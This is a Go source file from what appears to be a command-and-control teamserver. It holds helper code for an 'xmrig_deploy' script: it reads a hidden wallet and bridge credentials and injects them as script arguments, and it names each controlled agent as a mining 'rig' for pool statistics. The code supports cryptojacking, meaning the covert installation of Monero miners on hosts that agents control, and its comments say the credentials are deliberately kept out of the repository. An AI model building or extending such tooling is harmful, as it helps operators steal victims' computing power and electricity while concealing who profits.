package server

import (
	"AdaptixServer/core/utils/logs"
	"encoding/json"
	"os"
	"path/filepath"
	"strings"
)

// XmrigDeployConfig holds the server-side credentials the xmrig_deploy script
// needs. It never travels through the script library on disk and never
// appears in the repository: the teamserver reads it at run time and injects
// the values as script arguments, exactly like the persistence key.
type XmrigDeployConfig struct {
	Wallet    string `json:"wallet"`
	BridgeURL string `json:"bridge_url"`
	BridgeKey string `json:"bridge_key"`
}

// xmrigConfigPath is where the teamserver keeps the deployment credentials.
func xmrigConfigPath() string {
	return filepath.Join(logs.RepoLogsInstance.DataPath, "xmrig_deploy.json")
}

// loadXmrigDeployConfig reads the deployment credentials from disk. A missing
// file is not an error here: the caller decides whether the script can still
// run with operator-provided arguments.
func loadXmrigDeployConfig() XmrigDeployConfig {
	var cfg XmrigDeployConfig
	path := xmrigConfigPath()
	data, err := os.ReadFile(path)
	if err != nil {
		return cfg
	}
	if err := json.Unmarshal(data, &cfg); err != nil {
		logs.Warn("", "xmrig_deploy: config parse failed: %v", err)
		return XmrigDeployConfig{}
	}
	return cfg
}

// autofillXmrigDeployArgs injects the wallet and the bridge credentials into
// the xmrig_deploy invocation. Operators can still override any of them
// explicitly; only the missing ones are filled in.
func (ts *Teamserver) autofillXmrigDeployArgs(args []string) []string {
	has := func(flag string) bool {
		for _, arg := range args {
			if arg == flag {
				return true
			}
		}
		return false
	}

	cfg := loadXmrigDeployConfig()
	if cfg.Wallet != "" && !has("--wallet") {
		args = append(args, "--wallet", cfg.Wallet)
	}
	if cfg.BridgeURL != "" && !has("--bridge-url") {
		args = append(args, "--bridge-url", cfg.BridgeURL)
	}
	if cfg.BridgeKey != "" && !has("--bridge-key") {
		args = append(args, "--bridge-key", cfg.BridgeKey)
	}
	return args
}

// xmrigWorkerName derives a stable worker label from the agent id so that
// every rig shows up under a distinct name in the pool statistics.
func xmrigWorkerName(agentID string) string {
	name := strings.TrimSpace(agentID)
	name = strings.Map(func(r rune) rune {
		switch {
		case r >= 'a' && r <= 'z', r >= 'A' && r <= 'Z', r >= '0' && r <= '9':
			return r
		default:
			return '-'
		}
	}, name)
	name = strings.Trim(name, "-")
	if len(name) > 24 {
		name = name[:24]
	}
	if name == "" {
		name = "rig"
	}
	return name
}
